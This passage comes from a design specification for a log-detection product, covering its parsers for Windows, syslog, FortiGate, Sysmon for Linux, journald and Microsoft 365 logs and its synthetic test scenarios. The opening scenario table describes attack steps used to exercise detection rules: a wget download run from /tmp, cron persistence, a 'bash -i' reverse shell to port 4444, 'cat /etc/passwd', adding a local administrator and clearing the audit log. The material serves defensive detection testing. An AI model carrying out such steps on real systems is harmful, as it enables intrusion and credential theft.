| `local-admin-added` | ws-0142 | in the same session `soporte` creates `soporte2` (4720) and adds it to the built-in Administrators group, `Administradores` on this Spanish Windows (4732, SID `S-1-5-32-544`) | T1136.001, T1098.007 | `centinela-win-local-admin-group-member-added`; SigmaHQ `win_security_user_added_to_local_administrators.yml` |
| `audit-log-cleared` | ws-0142 | `soporte` clears the Security log (1102) and signs out | T1685.005 | `centinela-win-audit-log-cleared`; SigmaHQ `win_security_audit_log_cleared.yml` |
| `java-app-rce` | app-01 | from 203.0.113.120, commands through a flaw of the Java inventory service: request threads of the JVM start `/bin/sh -c id`, then a shell that downloads `/tmp/.inv-cache` with wget and runs it; the script makes `/tmp/.inv-cron` (`@reboot`) the crontab of the service account `inventario` and opens a reverse shell to port 4444 (`bash -i`), in which the attacker runs `whoami`, `uname -a` and `cat /etc/passwd`. Every child of the JVM is logged with `-` as its parent (§4.7) | T1190, T1059.004, T1105, T1053.003, T1033 | SigmaHQ `proc_creation_lnx_curl_wget_exec_tmp.yml`, `proc_creation_lnx_wget_download_suspicious_directory.yml`, `file_event_lnx_wget_download_file_in_tmp_dir.yml`, `proc_creation_lnx_schedule_task_job_cron.yml`, `net_connection_lnx_back_connect_shell_dev.yml`, `net_connection_lnx_susp_malware_callback_port.yml`, `proc_creation_lnx_susp_interactive_bash.yml`; not `proc_creation_lnx_susp_java_children.yml`, which reads the parent |

Windows command lines only need to satisfy their rules and are inert (documentation addresses, a harmless encoded command, no real tool). Windows background traffic (service-host housekeeping all day; Outlook, Chrome, documents, proxy and mail connections and downloads on working days) must not trigger any rule at any level. Neither must the Security background: service sign-ins under SYSTEM with their special privileges all day, the inventory server's network sign-in every four hours (10.20.0.60), and on working days the user's sign-in after at most two mistyped passwords and a few screen unlocks. It leaves out sign-outs and locks, which two informational SigmaHQ rules match one by one (`docs/decisions/S13.md`, S13-09). The Security scenarios happen at night, Lima time; the Sysmon ones during working hours.

The inventory server's background (S15) must not trigger any rule at any level either: every ten minutes cron runs the stock export as `inventario` (CRON's PAM session and command line in the journal; Sysmon's process starts of `/bin/sh -c`, the export script and `gzip`, and the file it writes), the Java service connects to PostgreSQL on db-01 (10.20.0.21) every 15 to 25 minutes, and on working days an administrator signs in from the bastion with a key, reads the service's log with `journalctl` and sometimes restarts it with sudo, which starts a new JVM. The scenario's commands are inert: documentation addresses and a script that only sets up persistence.

Background traffic must not trigger `high`/`critical` alerts: admins logging in with public keys from the office range, at most two consecutive password typos by staff, cron sessions every 5 minutes, routine sudo (`apt`, `systemctl`, `journalctl`), logind sessions, customer browsing (`/`, `/products/*`, `/cart`, static assets), search engine bots, a few 404s (`/favicon.ico`, an occasional `/wp-login.php`).

`samples/ground-truth.json`:

```json
{
  "seed": 42,
  "start": "2026-10-20T00:00:00Z",
  "days": 3,
  "scenarios": [
    {
      "id": "ssh-bruteforce",
      "host": "bastion-01",
      "techniques": ["T1110.001"],
      "start": "2026-10-21T03:12:00Z",
      "end": "2026-10-21T03:16:00Z",
      "entities": { "ips": ["203.0.113.45"], "users": ["root", "admin"] },
      "expected": ["centinela-ssh-bruteforce"]
    }
  ]
}
```

`expected` lists rule `name`s for Centinela rules (§6) and rule file names (without `.yml`) for SigmaHQ rules. The end-to-end test requires every expected rule to alert for the scenario's entities within its time range; other alerts for the same scenario are allowed.

### 4.4 Windows event log (S5, S13)

`packages/server/src/parsers/windows/`: one JSON event per line, in any of four shapes (`schema.ts`):

- nested, as Windows exports and `rules/sigma/regression/**/*.json` write it: `{"Event": {"System": {"Provider": {"#attributes": {"Name": "..."}}, "EventID": 4625, "Channel": "Security", "Computer": "ws-0187", "Keywords": "0x8010000000000000", "TimeCreated": {"#attributes": {"SystemTime": "..."}}}, "EventData": {...}}}`, with `UserData` instead of `EventData` for some events (1102, 104). An element of the envelope with nothing in it is `null` there, as the channel of a trace of ETW that was saved as a log, and says nothing (review of 0.4.4, R02);
- flat: `{"EventID": 1, "Computer": "WS-0142", "Channel": "...", "ProviderName": "...", "UtcTime": "...", "Image": "...", ...}`, every key also event data;
- Winlogbeat's: `{"@timestamp": "...", "winlog": {"event_id": "4625", "channel": "Security", "provider_name": "...", "computer_name": "...", "keywords": ["Audit Failure"], "event_data": {...}}}` (`event_id` a number in Winlogbeat 7, `user_data` instead of `event_data` for some events). The same event in nested and Winlogbeat form gives the same `NormalizedEvent`, apart from `message` and from what Winlogbeat itself changes: a value that Windows writes as a code (`%%8448`) is the text of that code in the language of the machine, the level of an event of the Security log is `information` (4 here, 0 in the log), and a line ends with LF alone. Thirteen SigmaHQ rules ask for such a code and see nothing in its documents (review of 0.4.4, R04);
- Fluent Bit's (its `winevtlog` input, S14): flat, with the keys its `pack.c` writes (`ProviderName`, `ProviderGuid`, `Qualifiers`, `EventID`, `Version`, `Level`, `Task`, `Opcode`, `Keywords` as `0x` and lower-case hexadecimal, or the number 0 when the event has none, `TimeCreated` as local time with its offset to the second, `2026-10-21 09:03:12 -0500`, `EventRecordID`, `ActivityID`, `RelatedActivityID`, `ProcessID`, `ThreadID`, `Channel`, `Computer`, `UserID`, `Message`), then the event data under `EventData` (with `event_data_as_map`, values typed as Windows types them: `UInt32` a number, `HexInt64` `0x` text, SIDs text) or, without names, under `StringInserts`. A flat record is Fluent Bit's when it has `EventData` or `StringInserts`, or both `ProviderGuid` and `EventRecordID`. Only the event data become fields, and `StringInserts` are the field `Data` (below): the envelope's other keys describe the record, not the event, and stay in the raw line. The same event in nested and Fluent Bit form gives the same `NormalizedEvent`, apart from `message` and a `ts` cut to the second for events without `UtcTime`.

What an event is comes from its provider, then its channel (`classify.ts`): the provider `Microsoft-Windows-Sysmon` is Sysmon whatever the channel says; otherwise the channel's Sigma service (`channels.ts`, the taxonomy appendix of the Sigma specification, with the names that Windows gives to eight of them, S76) decides, with `Security` and the two PowerShell operational channels read further. Without a channel, the Security auditing and PowerShell providers imply theirs. `windows_event` cannot tell what an event that names neither is: it becomes `other` with `{product: windows}`. `sysmon` is the same parser restricted to Sysmon: it takes an event that names neither for Sysmon, as S5 did, and an event from another provider becomes `other` with `{product: windows}`, so another provider's event 1 is never read as a process start.

Sysmon (`sysmon.ts`) has every event ID that the taxonomy gives a category. Each event also has `{product: windows, service: sysmon}`; an event ID the taxonomy does not name has only that.

| Event ID | action | category | Sigma categories |
| --- | --- | --- | --- |
| 1 | `process_start` | process | `process_creation` |
| 2 | `file_time_change` | file | `file_change` |
| 3 | `network_connection` | network | `network_connection` |
| 4, 16 | `sysmon_state_change`, `sysmon_config_change` | configuration | `sysmon_status` |
| 5 | `process_end` | process | `process_termination` |
| 6 | `driver_load` | driver | `driver_load` |
| 7 | `image_load` | library | `image_load` |
| 8 | `remote_thread_create` | process | `create_remote_thread` |
| 9 | `raw_disk_read` | file | `raw_access_thread` |
| 10 | `process_access` | process | `process_access` |
| 11 | `file_create` | file | `file_event` |
| 12 | `registry_key_create` (`EventType: CreateKey`), `registry_key_delete` (`DeleteKey`), `registry_value_delete` (`DeleteValue`), else `registry_change` | registry | `registry_add`, `registry_delete` or none, then `registry_event` |
| 13 | `registry_value_set` | registry | `registry_set`, `registry_event` |
| 14 | `registry_key_rename` | registry | `registry_rename`, `registry_event` |
| 15 | `file_stream_create` | file | `create_stream_hash` |
| 17, 18 | `pipe_create`, `pipe_connect` | file | `pipe_created` |
| 19, 20, 21 | `wmi_filter_register`, `wmi_consumer_register`, `wmi_binding_register` | configuration | `wmi_event` |
| 22 | `dns_query` | network | `dns_query`, and `dns`, which is for any log of DNS (S25, §5.10) |
| 23 | `file_delete` | file | `file_delete` |
| 24 | `clipboard_change` | other | `clipboard_capture` |
| 25 | `process_tampering` | process | `process_tampering` |
| 26 | `file_delete_detected` | file | `file_delete_detected`, `file_delete` (S76) |
| 27, 28 | `file_block_executable`, `file_block_shredding` (failure) | file | the same names |
| 29 | `file_executable_detected` | file | `file_executable_detected` |
| 255 | `sysmon_error` (failure) | configuration | `sysmon_error` |

Outcome `success` unless noted. `user` is the account in `User` (`DOMAIN\name` gives `user` and `user.domain`); `srcIp`/`srcPort` come from `SourceIp`/`SourcePort` for event 3 only, the remote end goes to `destination.ip`/`destination.port`.

The Security log (`security.ts`): each event below has an `action`, a `category` and an outcome; the audit result of the keywords (`Audit Success`, `Audit Failure`) overrides the outcome. The event must come from the provider that writes it (`Microsoft-Windows-Security-Auditing`, or `Microsoft-Windows-Eventlog` for 1102) or name none; any other Security event is `other`.

| Event ID | action | category | `user` |
| --- | --- | --- | --- |
| 4624, 4625 | `windows_logon` (success, failure) | authentication | `TargetUserName`; `srcIp`/`srcPort` from `IpAddress`/`IpPort` |
| 4634, 4647 | `windows_logoff` | session | `TargetUserName` |
| 4648 | `explicit_credentials_logon` | authentication | `SubjectUserName`; the credentials used in `user.target.*`; `srcIp` |
| 4672 | `special_privileges_assigned` | iam | `SubjectUserName` |
| 4688, 4689 | `process_start`, `process_end` | process | `TargetUserName` (Windows 10 and later), else `SubjectUserName` |
| 4697; 4698 to 4702 | `service_installed`; `scheduled_task_created`, `_deleted`, `_enabled`, `_disabled`, `_updated` | configuration | `SubjectUserName` |
| 4719 | `audit_policy_changed` | configuration | `SubjectUserName` |
| 4768, 4771 | `kerberos_logon` (S63): a ticket that a domain controller gave, or did not | authentication | `TargetUserName`; `srcIp`/`srcPort` from `IpAddress`/`IpPort` |
| 4769 | `kerberos_service_ticket` (S63): access to a service, asked for with that ticket | authentication | `TargetUserName` without the domain that this one event adds to it; `srcIp`, `srcPort` |
| 4776 | `ntlm_logon` (S63): a password that was checked by NTLM, whichever machine it was for | authentication | `TargetUserName`; no address, only `Workstation` |
| 4720, 4722 to 4726, 4738, 4740, 4767 | `user_created`, `user_enabled`, `password_change_attempt`, `password_reset`, `user_disabled`, `user_deleted`, `user_changed`, `user_locked_out`, `user_unlocked` | iam | `TargetUserName` |
| 4727, 4731, 4754 / 4730, 4734, 4758 / 4735, 4737, 4755 | `group_created` / `group_deleted` / `group_changed` | iam | none; the group in `group.name`, `group.domain`, `group.id` |
| 4728, 4732, 4756 / 4729, 4733, 4757 | `user_added_to_group` / `user_removed_from_group` | iam | the member's common name from `MemberName`, absent for a local account; `MemberSid` in `user.id`; the group in `group.*` |
| 1102 | `audit_log_cleared` | configuration | `SubjectUserName` |

In 4768, 4769 and 4776 the same event says that it went well and that it did not. When the keywords do not say which, `Status` does: 0 is a success, and any other number a failure.

`user.domain` and `user.id` come with the account. Event 4688 is also `{product: windows, category: process_creation}`, and every Security event gets the field names of pySigma's Windows audit pipeline next to its own, unless the data has them: `Image` (`NewProcessName`), `ParentImage` (`ParentProcessName`), `Details` (`NewValue`), `LogonId` (`SubjectLogonId`). SigmaHQ's process creation rules, written for Sysmon, read event 4688 as a backend with that pipeline would; fields that only Sysmon has (`OriginalFileName`, `Hashes`, `ParentCommandLine`, ...) stay absent, so items that need them do not match. Process ids in hexadecimal (`0x1cf4`) are read into `process.pid` and `process.parent.pid`.

PowerShell: event 4104 (a script block) is `powershell_script_block` (category process) with `{product: windows, category: ps_script}`; the channels' other events are `other`, by service only.

OpenSSH (`openssh.ts`, S83): its log, `OpenSSH/Operational`, has events 3 and 4 with two values, `process` (which of its programs wrote it) and `payload` (what it said). A message of `sshd`, `sshd-session` or `sshd-auth` is read as the same line of an auth.log is (§4.1), with the same actions, user, address and fields, and `process.name` is that program. OpenSSH writes a `\` twice, so `ANDES\\maria` is `maria` of `ANDES`. The Security log has an event 4625 for each password too, without the address, and calls `NOUSER` whoever is not there.

Microsoft Defender (S25): an event about a threat also has `{product: windows, category: antivirus}`. They are eight: that it is there (1006, 1116), that something behaves like one (1015), what was done about it (1007, 1117) and that it could not be done (1008, 1118, 1119). All of them name the threat and where it is.

Fields (`fields.ts`): `EventData` keys become fields as Windows names them, with their spaces removed (`New Value` → `NewValue`, as SigmaHQ's rules write them); the children of the element under `UserData` (Winlogbeat's `user_data`, without `xml_name`) are added the same way. A list is its texts, one in each line, and any other object is JSON text. Data that Windows writes without names are the field `Data`, which is what SigmaHQ's rules call them, whether the line has `["a", "b"]`, `{"#text": ["a", "b"]}` or Fluent Bit's `StringInserts`; every event of the Application log has `Data`, with the values of its named data when they have names (S73-04), and `Message`, which is its text or the same values (S76). Exchange's log (`MSExchange Management`) has `Data` the same way, because Winlogbeat names what Windows left without a name by its place (`param1`, `param2`), and the two rules for that log ask for `Data` (before-next review, R09). `LogonProcessName` loses the spaces with which Windows ends it (S73-05). Keys that are not field names (`^[A-Za-z][A-Za-z0-9_]{0,127}$` once spaces are removed: dotted shipper keys, `@timestamp`, `#attributes`, `__proto__`) stay out, at most 256 per event, the first value of a name winning. From the envelope: `EventID` and `Provider_Name` always (they win over data of that name), `Computer` and `Channel` when the data has none (event 104 names the log it cleared in its own `Channel`), `Level` and `Keywords` as Windows writes them but for Sysmon's events, which are all the same (S76), and `event.code`, `event.provider` and `winlog.channel`, from which `db/logsources.ts` rebuilds the logsources of a stored event, with Sysmon's `EventType`. An event stored before S13 has no `event.code` and keeps the logsources S5 gave it. Time is `UtcTime`, else `SystemTime`, `TimeCreated`, `@timestamp` or `winlog.time_created`, read as UTC; `host` is the computer, else the ingest context's. ECS-style keys are added next to the Sigma ones (§3.1).

The SigmaHQ regression samples are not JSON lines: each file is pretty-printed JSON, and 11 of the 441 files hold several objects back to back, so they are read with a streaming JSON decoder. A sample file is named `<rule id>.json` and sits in `rules/sigma/regression/windows/<rule folder>/<rule file name without .yml>/`; `info.yml` lists the rule under `rule_metadata` and the expected matches in `match_count`. Each sample is sent through the `windows_event` parser and must route to its rule and match (§13, `docs/rules-report.md`).

The files in which Windows keeps its logs (`.evtx`) are read in the browser of whoever uploads one (`packages/web/src/features/ingest/evtx/`, S73), which sends each event in the nested shape. The log in which a Windows gathers the events of others (Forwarded Events) is read too: each event there is whole, and not a template with its values (S84). An event of the file that cannot be read is the line `null`, which the parser rejects and the answer counts.

### 4.5 Syslog (S16)

`packages/server/src/parsers/syslog/`. A line is either the collector's envelope (it starts with `{`) or a syslog message as text, from a file, `npm run ingest` or a shipper (`envelope.ts`):

```json
{"message":"<86>Oct 21 14:03:12 bastion-01 sshd[1234]: Failed password for root from 203.0.113.45 port 50122 ssh2","product":"linux","transport":"tls","peer":"10.20.0.7","received":"2026-10-21T19:03:12.481Z","hosts":["bastion-01"]}
```

`product` must match `^[a-z][a-z0-9_-]{0,31}$`, `transport` is `udp`, `tcp`, `tls` or `mtls`, `peer` is an address and `received` a timestamp with its offset. `hosts` holds 1 to 32 patterns of at most 256 characters, each a host name (letters, digits, `.`, `_`, `-`, and `:` for an IPv6 address) or the start of one followed by `*`. Other keys are ignored. An envelope that fails these checks is rejected (`invalid syslog envelope`).

`hosts` is the list of hosts the sender's messages may name (§2.4, S16-R08). When a message names a host, in its header here or in `devname` for FortiGate (§4.6), and no pattern matches it, the message is rejected with `host not allowed for this sender`: it is never stored under another name. Patterns are compared like a token's hosts (§9): an exact name or a prefix, without regard to ASCII case, as text. A message that names no host takes the request's host, which is not checked against the list: the collector chose it. A line that is not an envelope, and an envelope without `hosts` (a shipper's own, an older collector's), are held to the token's scope alone, which is checked after this in every case. The envelope is read once: a message that is itself the JSON text of an envelope stays the text of an event.

`host` is a host name of at most 255 characters, for a sender that is one host whatever its messages say (`single_host`, §2.4, S65). The event is of that host, and the name that the message gives stays in `log.syslog.hostname`, or in `devname` and `observer.name` for FortiGate. The token's scope is checked after this too.

Headers (`header.ts`): `<PRI>` (0 to 191; beyond it the line is rejected), then RFC 5424 (`VERSION TIMESTAMP HOSTNAME APP-NAME PROCID MSGID STRUCTURED-DATA MSG`, with `-` for a missing part, the structured data kept as written, a BOM before the message removed, and a MSGID longer than 32 characters cut there, between two characters, S16-R11) or RFC 3164 (`Mmm dd hh:mm:ss HOSTNAME TAG[PID]: MSG`, also with the RFC 3339 timestamp rsyslog writes in the same place, and without HOSTNAME when a tag follows the timestamp). A line without `<PRI>` is read with the RFC 3164 shapes, as a file line. A header Centinela does not know (a device's own format) leaves the whole text as the message. Timestamps without a year or an offset follow §4.1, with the receive time from the envelope, else `IngestContext.receivedAt`; a header without a timestamp gives the receive time, and a timestamp that is not a date rejects the line.

The event's `host` is the one of the envelope, else the header's HOSTNAME, else the request's; a HOSTNAME its sender may not name rejects the message and is never replaced (above); `process.name` and `process.pid` come from the tag, or from APP-NAME and PROCID. For the product `linux` the message is classified like an auth.log line (§4.1), so an SSH brute force sent over syslog gives the same events, logsources and alerts as the same lines read from the file (`test/e2e/collector.test.ts`); for any other product, or none, `action` is `other`. The program maps to the service SigmaHQ uses (`sshd-session` → `sshd`, `CRON` and `crontab` (S15) → `cron`, `freshclam` → `clamav`, `guacd` → `guacamole`), and for `linux` the facility decides between `auth` (4 and 10, what `/var/log/auth.log` holds) and `syslog`; a file line has no facility, so an auth message the classifier recognizes counts as `auth`. `message` is the syslog message as received, so keyword rules search it. `db/logsources.ts` rebuilds the logsources from `syslog.product`, `process.name`, `log.syslog.facility.code` and `action`.

### 4.6 FortiGate (S16)

`packages/server/src/parsers/fortigate/`: FortiOS's syslog in its default format, `<189>date=2026-10-21 time=14:03:12 devname="fw-01" devid="FGT60F..." eventtime=1792609392123456789 tz="-0500" logid="0000000013" type="traffic" subtype="forward" ...`, also behind an RFC 5424 or RFC 3164 header a relay adds, as text or in the collector's envelope (§4.5). The `csv` and `cef` formats are rejected with a reason that says to use the default one. FortiGate is the firewall the plan names when no pilot has chosen a device, as none had when S16 ran (`docs/decisions/S16.md`).

Pairs (`pairs.ts`): quoted values, with `\"` and `\\` escaped, or unquoted ones up to the next space, read in one pass. Keys outside `^[A-Za-z][A-Za-z0-9_-]{0,63}$` are skipped, the first value of a key wins, and at most 256 pairs are read. Every pair is a field under its FortiOS name, which is what SigmaHQ's FortiGate rules test (`action`, `cfgpath`).

Time: `eventtime` (epoch seconds, milliseconds, microseconds or nanoseconds, by its number of digits; ignored outside 2000 to 2100), else `date` and `time` with `tz` (`-0500`), else the wall time in `IngestContext.timezone`, else the header's, else the receive time. Host: the one of the envelope, else `devname`, else the header's, else the request's; a `devname` or header host outside the `hosts` of the envelope rejects the message (§4.5).

| Log | action | category | outcome |
| --- | --- | --- | --- |
| `type=traffic` | `firewall_traffic` | network | `success` for accept, close, timeout, client-rst, server-rst and start; `failure` for deny, block and drop; `unknown` otherwise |
| `type=event`, logid 32001 or 32002 (administrator login) | `admin_login` | authentication | from `status`, else from the number |
| `type=event`, logid 32021 (no more logins are taken from an address) | `admin_login_blocked` (S64) | authentication | failure |
| `type=event`, logid 32003 | `admin_logout` | session | success |
| `type=event`, `action=ssl-login-fail` | `vpn_login` | authentication | failure |
| `type=event`, `action=negotiate` that failed, with the name of a person | `vpn_login` (S64) | authentication | failure |
| `type=event`, `action=tunnel-up`, of a person | `vpn_tunnel_up` | authentication (S64) | success |
| `type=event`, `action=tunnel-up`, between two offices | `vpn_tunnel_up` | session | success |
| `type=event`, `action=tunnel-down` | `vpn_tunnel_down` | session | success |
| `type=event`, `subtype=user`, `action=authentication` (somebody who signs in to go through the firewall) | `firewall_login` (S64) | authentication | from `status` |
| `type=event`, the configuration taken out: logid 32095 with `action=download` and the configuration in `msg`, 32143 (by SCP) and 32145 | `config_download` (S64) | configuration | from `status`, else success |
| `type=event` with `cfgpath` (logid 44546 and 44547) | `config_change` | configuration | success |
| any other `event` | `firewall_event` | other | unknown |
| `type=utm` | `utm_<subtype>` | network | unknown |

`user` is `user` (for traffic, also `unauthuser`); `source.ip` is `srcip`, `remip` for VPN logs, or the address in `ui` (`https(203.0.113.9)`, or the address alone when the logins are disabled). In an IPsec log the person is in `eapuser` (IKEv2) or `xauthuser` (IKEv1), and `user` is what the other end calls itself, an address or the name of an office: without one of the first two the event has no user, and the tunnel is not a sign-in (S64). `destination.ip`, `destination.port`, `network.transport` (from `proto`) and `observer.vendor`, `observer.product`, `observer.name` and `observer.serial_number` are added. Logsources are `{product: fortigate, service: <type>}`, the shape SigmaHQ's seven FortiGate rules use (`service: event`). A log that SigmaHQ has rules for no product about also has their category (S25), and the rules find its fields under the names that they use (§5.10):

| Log | category |
| --- | --- |
| `type=utm`, `subtype=webfilter`; `type=traffic`, `subtype=http-transaction` | `proxy` |
| `type=utm`, `subtype=dns`; `type=dns`, as FortiOS 6.0 writes it | `dns` |
| `type=utm`, `subtype=virus`, when it names what was found (`virus`): a file that was too big to look at is no threat | `antivirus` |
| any other `type=traffic` | `firewall` |

### 4.7 Sysmon for Linux (S15)

`packages/server/src/parsers/sysmon-linux/`: the events Sysmon for Linux writes to syslog, one XML event per message, as rsyslog stores them in `/var/log/syslog`:

```text
2026-10-21T14:03:12.131204-05:00 app-01 sysmon: <Event><System><Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/><EventID>1</EventID>...<Channel>Linux-Sysmon/Operational</Channel><Computer>app-01</Computer>...</System><EventData><Data Name="RuleName">-</Data><Data Name="UtcTime">2026-10-21 19:03:12.127</Data>...<Data Name="ParentUser">-</Data></EventData></Event>
```

Sysmon opens syslog as `sysmon`, with the `user` facility and no pid, and formats each event with pugixml (raw, without a declaration). The source is `line`, so an NDJSON object's `message` holds the line (Fluent Bit's `tail`). The header is read as in §4.5 (RFC 3164, the RFC 3339 time rsyslog writes in its place, or RFC 5424, with or without `<PRI>`), and a line may also be the bare XML; a header whose program is not `sysmon` rejects the line.

The XML (`xml.ts`) is read by a reader of this one schema, not a general XML parser: one `Event` holding one `System` and at most one `EventData`; in `System`, elements with attributes and text, of which it keeps `Provider`'s `Name`, `EventID`, `TimeCreated`'s `SystemTime`, `Channel` and `Computer`; in `EventData`, `Data` elements, kept as `Name` and text in order. Limits: 65,536 characters (`MAX_LINE_LENGTH`, where a longer line is cut), three levels, 320 elements, 8 attributes per element of at most 1,024 characters, names of at most 64 ASCII characters. It decodes the five predefined entities and character references, which pugixml writes for `&`, `<`, `>`, `"` and control characters; a reference to NUL, a surrogate or a code point past Unicode is rejected. A DOCTYPE, any other entity, comments, CDATA, processing instructions (the XML declaration included), text where the schema has elements and anything after the event are rejected, with a fixed reason that never quotes the input. The reader makes one pass with an index, so its time is linear in the input; what hostile input costs is measured in `docs/decisions/S15.md` (S15-04).

An event that ends early is not hostile input: rsyslog cuts a message at its size limit, 8 KB by default, and a line is read up to `MAX_LINE_LENGTH`. When the input ends after `System` does, the event is read up to the cut: the `Data` elements that arrived whole and what arrived of the value the cut fell in, with `log.flags: truncated` in its fields. Everything before the cut is checked as above. The rules see the fields before the cut and none after it, so text past the cut is not matched and a filter on a later field cannot leave the event out. Input that ends before `System` does is rejected: it has no `EventID` to be read by (S15-R01, `docs/decisions/S15-review.md`; the session rejected every cut event, S15-03, which hid a process with a padded command line and every child of a service with a long one).

Mapping (`event.ts`): `sysmonLinuxParts` takes the envelope (`EventID`, provider, channel, computer) and the event data as name/value pairs, not XML, so every reader of these events shares it. Sysmon for Linux writes event IDs 1, 3, 4, 5, 9, 10 (for `ptrace`), 11, 16, 23 and 255, which mean what they mean on Windows: the table of §4.4 gives their action, category and Sigma categories. Event 100 (an eBPF program loaded) exists on Linux only; it is `ebpf_program_load`, category driver, with no Sigma category. Linux-only IDs are a table of their own (`LINUX_ONLY_EVENTS`). Logsources are `{product: linux, category: <c>}` for each Sigma category, then `{product: linux, service: sysmon}`. The provider must be `Linux-Sysmon` or absent; an event of another provider is rejected.

Fields: the event data under Sysmon's names (`Image`, `CommandLine`, `CurrentDirectory`, `User`, `ParentImage`, `DestinationIp`, `TargetFilename`, ...), by the rules of §4.4 (names that are not field names left out, the first value of a name winning, at most 256); from the envelope `EventID` and `Provider_Name` always, `Channel` and `Computer` when the data has none, `event.code` and `event.provider`, from which `db/logsources.ts` rebuilds the logsources; and the ECS-style keys of Sysmon on Windows. Values stay as logged: Sysmon writes `-` for a value it does not have, which the Sigma field keeps and the ECS-style key leaves out. `user` is `User` (a Linux account has no domain); `srcIp`/`srcPort` come from `SourceIp`/`SourcePort` for event 3, as on Windows. Time is `UtcTime`, else `SystemTime`, both UTC, else the syslog header's; `host` is `Computer`, else the header's host name, else the request's. `message` is the line.

The parent process: when Sysmon cannot resolve the parent of a new process it writes the zero GUID and `-` in `ParentImage`, `ParentCommandLine` and `ParentUser`, and for the child of a thread other than the main one (a JVM's request threads, any multithreaded server) the thread's id in `ParentProcessId` (microsoft/SysmonForLinux#253). Centinela keeps what was logged and does not guess the parent, so a rule that tests `ParentImage` or `ParentCommandLine` cannot match such a child. `docs/DETECTION.md` explains the gap, and `npm run rules:report` lists the vendored Linux rules that read those fields.

Of a parent that it does resolve, Sysmon 1.6.0 logs only the first word of the command line. The pipeline completes it (S15b-04, `packages/server/src/pipeline/parent-command-lines.ts`), in the events of `sysmon_linux` and `journald`, after they are parsed and before they are stored: `ParentCommandLine` and `process.parent.command_line` take the `CommandLine` of the event in which the parent started, when that event has the same source, host, GUID and process ID and its command line goes on from the logged word. `process.parent.command_line_logged` keeps what Sysmon wrote and says that the event was completed; `message` is not touched. The starts are in memory, up to 8,000,000 characters of names and command lines, the ones of ended processes leaving first and then those used longest ago. A parent that is not there is looked up once among the stored events (`db/process-starts.ts`), at most 200 for each batch of events, with a limit of two seconds; a search that fails leaves the events as logged, goes to `onBackgroundError` as `event-completion`, and none is made for a minute. So the rules see the same as the page of the event, and so does whoever reads it later.

### 4.8 journald (S15)

`packages/server/src/parsers/journald.ts`: one journal entry as JSON, as `journalctl -o json` writes it and as Fluent Bit's `systemd` input sends it (journald's names, its `Lowercase` and `Strip_Underscores` options off, their default). The source is `object`.

```json
{"__CURSOR":"s=...;i=1a2b3;b=...","__REALTIME_TIMESTAMP":"1792609392131204","_HOSTNAME":"bastion-01","SYSLOG_IDENTIFIER":"sshd","SYSLOG_PID":"4123","SYSLOG_FACILITY":"4","PRIORITY":"6","MESSAGE":"Failed password for root from 203.0.113.45 port 50122 ssh2","_PID":"4123","_UID":"0","_COMM":"sshd","_SYSTEMD_UNIT":"ssh.service","_TRANSPORT":"syslog"}
```

Values are text; journald writes an array of bytes for data that is not printable UTF-8 (decoded as UTF-8) and an array of values for a field an entry repeats (the first is read). `journalctl` writes `null` for a field over 4,096 bytes unless it runs with `--all`: a `null` MESSAGE rejects the entry with a reason that says so. The entry is checked with zod: the fields Centinela reads must have one of these shapes, and others are ignored. An entry without MESSAGE is rejected.

An entry may be longer than a line: its message sits inside JSON, as text or as one number per byte, and Sysmon writes events over 64 KB. Entries up to 1 MiB are read (`MAX_JSON_LINE_LENGTH`; a syslog datagram carries about 200 KB, so no entry Sysmon's message can make is longer), and the message of each is cut at `MAX_LINE_LENGTH` like every line. `npm run ingest` reads a file of any source that is JSON with that limit, where it cuts the lines of the others at `MAX_LINE_LENGTH`. A longer entry is rejected and not read up to the cut: who wrote it may come after that (S15-R01, S69-06).

Routing, by `SYSLOG_IDENTIFIER`, else the trusted `_COMM`:

- `sysmon`, with XML in MESSAGE, from a sender journald knows as `sysmon` (`_COMM` is `sysmon` or absent) and as root (`_UID` is 0 or absent): a Sysmon for Linux event, read and mapped as in §4.7, an event that ends early included. Any local user can log under that identifier (`logger -t sysmon`); such an entry stays an ordinary message.
- anything else: classified like an auth.log line (§4.1), with the logsources of a `linux` syslog sender (§4.5): `{product: linux, service: <program>}`, then `{product: linux, service: auth}` for the `auth` and `authpriv` facilities and `{product: linux, service: syslog}` for the others. An sshd or sudo entry gives the event its auth.log line gives, with journald's fields added (`test/parsers/journald.test.ts` compares them).

Fields: for every entry, `log.syslog.facility.*` and `log.syslog.severity.*` (from `SYSLOG_FACILITY` and `PRIORITY`), `journald.cursor`, and what journald itself knows about the program that logged (`journald.pid`, `journald.uid`, `journald.gid`, `journald.process.name`, `journald.process.executable`, `journald.process.command_line`, `systemd.unit`, `systemd.transport`); for an ordinary message also `process.name` (the program) and `process.pid` (`SYSLOG_PID`, else `_PID`). Time: Sysmon's own time for its events; else `_SOURCE_REALTIME_TIMESTAMP` (when the message was sent), `__REALTIME_TIMESTAMP` (when journald received it), the shipper's `date`, `SYSLOG_TIMESTAMP` (read like an RFC 3164 time, §4.1) and the receive time; a time that is named and does not parse rejects the entry. `date` is how Fluent Bit sends the journal's time of an entry (S14b): its `systemd` input sends the fields of the entry, which do not include `__REALTIME_TIMESTAMP`, and keeps that time as the record's, which the output of a host's configuration writes under `date` (§2.5). It is read as ISO 8601 in UTC, or as a number of seconds or of milliseconds since the epoch; no journal field can have that name, since journald takes upper-case letters, digits and `_`. `host` is Sysmon's `Computer` for its events, else `_HOSTNAME`, else the request's. `message` is the decoded MESSAGE, what the program logged, and a keyword rule searches it as an auth.log line, with the program in front as rsyslog writes it (`pkexec[48213]: `, S76). `db/logsources.ts` rebuilds the logsources from `event.code` (Sysmon's events only), `process.name`, `log.syslog.facility.code` and `action`.

### 4.9 Microsoft 365 (S17)

`packages/server/src/parsers/m365/`: one record of Microsoft 365's unified audit log as the Office 365 Management Activity API returns it (Microsoft's "Office 365 Management Activity API schema"), or the connector's envelope around one (§2.6):

```json
{"m365":{"Id":"…","RecordType":15,"CreationTime":"2026-12-07T10:55:00","Operation":"UserLoginFailed","OrganizationId":"…","UserId":"ana@example.org","ActorIpAddress":"203.0.113.20","LogonError":"InvalidUserNameOrPassword","ErrorNumber":"50126"},"domains":["example.org","example.onmicrosoft.com"]}
```

A record must be a JSON object with the common schema's `Id`, `RecordType` (an integer), `CreationTime` and `Operation`; otherwise the line is rejected (`not a Microsoft 365 audit record`). The envelope adds the organization's mail domains from the connector's settings (at most 50 domain names; anything else in it makes the line `invalid Microsoft 365 envelope`) and is read once: a record that is itself an envelope stays a record. A record sent by a shipper or read from a file has no envelope and no domains.

